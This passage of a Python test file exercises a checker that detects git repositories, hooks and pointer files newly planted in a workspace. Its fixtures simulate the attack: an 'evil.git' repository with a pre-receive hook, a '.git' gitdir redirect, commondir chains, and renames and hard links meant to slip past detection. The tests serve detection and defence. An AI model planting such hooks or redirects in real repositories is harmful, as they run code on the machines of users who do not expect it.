    admin = git / "worktrees" / "wt"
    if where == "worktree":
        admin.mkdir(parents=True)
        (admin / "HEAD").write_text("ref: refs/heads/wt\n")
        (admin / "commondir").write_text("../..\n")
    pointer = admin / "commondir" if where == "worktree" else git / "commondir"

    def command():
        _chain(ws / "chain", 1500)
        pointer.write_text(str(ws / "chain" / "0") + "\n")
    [frame] = _turn(ws, command)
    assert "partial" not in frame
    assert [(item["kind"], item["path"]) for item in frame["items"]] == [("pointer", str(pointer.relative_to(ws)))]
    git_turn_check.answer(frame["card_id"], keep=True)
    [later] = _turn(ws, lambda: _git_folder(ws / "x.git", {"pre-receive": HOOK}))
    assert [(item["kind"], item["path"]) for item in later["items"]] == [
        ("repository", "x.git"), ("hook", "x.git/hooks/pre-receive")] and "partial" not in later


def test_any_error_in_one_git_folder_leaves_the_walk_going(ws, monkeypatch):
    real = git_turn_check._commondir

    def failing(git, *args):
        if git.name == "bad.git":
            raise RecursionError("stand-in")
        return real(git, *args)
    monkeypatch.setattr(git_turn_check, "_commondir", failing)

    def command():
        _git_folder(ws / "bad.git")
        _git_folder(ws / "good.git", {"post-update": HOOK})
    [frame] = _turn(ws, command)
    assert "good.git/hooks/post-update" in [item["path"] for item in frame["items"]]
    assert frame["partial"] == "a git folder it couldn't read (RecursionError)"


def test_the_config_reader_is_linear():
    """Review 3, blocker 2: one line of `[a]` repeated, 1 MiB, took about 50 s (quadratic); now well under a second."""
    text = "[a]" * 349525 + "\n[core]\n\thooksPath = h\n"
    started = time.monotonic()
    assert git_turn_check._hooks_path(text) == "h"
    assert time.monotonic() - started < 2


def test_git_splits_config_lines_at_a_newline_only():
    """Review 3 (non-blocking 6): Python's splitlines also splits at \\v, \\f, \\x1c–\\x1e, \\x85, U+2028/2029."""
    assert git_turn_check._hooks_path("[x]\nfoo = x\v[core]\nhooksPath = /p\n") is None
    assert git_turn_check._hooks_path("[core]\nfoo = x\v[x]\nhooksPath = /p\n") == "/p"


def test_a_config_is_read_once_while_it_is_unchanged_and_a_hooks_folder_listed_once_per_walk(ws, monkeypatch):
    shared = ws.parent / "shared-hooks"         # outside the work folder: listed only as a hooks folder
    shared.mkdir()
    for i in range(3):
        _git_folder(ws / f"r{i}.git", config=f"[core]\n\tbare = true\n\thooksPath = {shared}\n")
    reads, listings = [], []
    real_read, real_scandir = git_turn_check._read_small, os.scandir
    monkeypatch.setattr(git_turn_check, "_read_small", lambda path: reads.append(path) or real_read(path))
    monkeypatch.setattr(git_turn_check.os, "scandir",
                        lambda path: listings.append(os.fspath(path)) or real_scandir(path))
    git_turn_check.scan(ws, time.time() + 3600)
    git_turn_check.scan(ws, time.time() + 3600)
    assert sorted(p.name for p in reads) == ["config"] * 3              # three configs, each read once in two walks
    assert listings.count(str(shared)) == 2                             # once per walk, not once per repository


def test_a_walk_stops_at_its_time_limit_and_says_so(ws, monkeypatch):
    _git_folder(ws / "x.git")
    monkeypatch.setattr(git_turn_check, "_WALK_S", -1.0)
    assert git_turn_check.scan(ws, time.time()).partial == "it took longer than -1 s"


def test_a_waiting_item_renamed_or_moved_comes_back_where_it_is(ws):
    """Review 3, blocker 3: after "I'll delete it", a rename made the card stop coming back with the files still
    there. Now each comes back named where it is."""
    def command():
        _git_folder(ws / "evil.git", {"pre-receive": HOOK})
        (ws / "sub").mkdir()
        (ws / "sub" / ".git").write_text("gitdir: ../evil.git\n")
        time.sleep(0.1)                     # older than the check's slack: found again only by its identity
    [first] = _turn(ws, command)
    assert [(item["kind"], item["path"]) for item in _items([first])] == [
        ("repository", "evil.git"), ("hook", "evil.git/hooks/pre-receive"), ("pointer", "sub/.git")]
    git_turn_check.answer(first["card_id"], keep=False)

    def moved():
        os.rename(ws / "evil.git", ws / "evil2.git")
        (ws / "deep").mkdir()
        os.rename(ws / "sub", ws / "deep" / "sub2")
    [again] = _turn(ws, moved)
    assert [(item["kind"], item["path"]) for item in _items([again])] == [
        ("pointer", "deep/sub2/.git"), ("repository", "evil2.git"), ("hook", "evil2.git/hooks/pre-receive")]
    git_turn_check.answer(again["card_id"], keep=False)
    [still] = _turn(ws, lambda: None)
    assert len(still["items"]) == 3


def test_a_hooks_folder_renamed_into_a_known_repository_is_named(ws):
    """Review 3 (non-blocking 2): a rename sets only the renamed folder's change time, so its hooks looked old."""
    git = _git_folder(ws / "x.git")
    (ws / "prepared").mkdir()
    (ws / "prepared" / "pre-receive").write_text(HOOK)
    time.sleep(0.1)

    def command():
        os.rename(git / "hooks", ws / "old-hooks")
        os.rename(ws / "prepared", git / "hooks")
    assert [(item["kind"], item["path"]) for item in _items(_turn(ws, command))] == [
        ("hook", "x.git/hooks/pre-receive")]


def test_the_lift_is_held_for_a_config_with_a_second_name_or_a_link_or_a_short_walk(ws, monkeypatch):
    git = _git_folder(ws / "app" / ".git")
    assert git_turn_check.lift_allowed(ws) == (True, "")
    os.link(git / "config", ws / "other")
    lift, note = git_turn_check.lift_allowed(ws)
    assert not lift and "a hard link" in note
    os.unlink(ws / "other")
    (git / "config").rename(ws / "real-config")
    (git / "config").symlink_to(ws / "real-config")
    assert not git_turn_check.lift_allowed(ws)[0]
    (git / "config").unlink()
    (ws / "real-config").rename(git / "config")
    monkeypatch.setattr(git_turn_check, "MAX_FOLDERS", 1)
    lift, note = git_turn_check.lift_allowed(ws)
    assert not lift and "more than 1 folders" in note


def test_the_walk_never_lists_closed_or_private_folders(ws, monkeypatch):
    """Review 3 (non-blocking 1): main's walk skipped the user's closed folders and the home folder's private ones
    (macOS asks before an app reads them); the check's walk now does too, so a hook in one is neither read nor shown."""
    monkeypatch.setattr(Path, "home", classmethod(lambda cls: ws))
    _git_folder(ws / "Documents" / "proj.git", {"pre-receive": HOOK})
    _git_folder(ws / "shut" / "x.git", {"pre-receive": HOOK})
    _git_folder(ws / "open" / "y.git", {"pre-receive": HOOK})
    found = git_turn_check.scan(ws, 0, None, closed=[ws / "shut"])
    assert sorted(item.path for item in found.items if item.kind == "repository") == [str(ws / "open" / "y.git")]
